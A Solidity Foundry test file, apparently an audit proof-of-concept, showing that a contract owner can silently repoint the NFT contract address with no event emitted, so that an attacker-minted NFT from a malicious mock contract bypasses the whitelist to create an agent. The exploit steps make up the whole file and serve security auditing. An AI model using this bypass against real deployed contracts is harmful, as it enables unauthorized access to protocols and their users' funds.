// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "forge-std/Vm.sol";

contract Exploit_9011_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        // 1. Deploy malicious NFT contract controlled by attacker
        MockERC721 evilNFT = new MockERC721();

        // 2. Owner silently repoints NFT contract (no event emitted)
        vm.recordLogs();
        blueprint.setNFTContractAddress(address(evilNFT));
        Vm.Log[] memory logs = vm.getRecordedLogs();
        assertEq(logs.length, 0, "event emitted on setNFTContractAddress");

        // 3. Mint NFT to attacker on malicious contract
        evilNFT.mint(attacker, 1);

        // 4. Attacker creates agent without whitelist via repointed NFT contract
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(
            projectId, "base64Proposal", address(0), "https://server", 1
        );
        assertTrue(reqId != bytes32(0), "agent not created");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");
    }
}
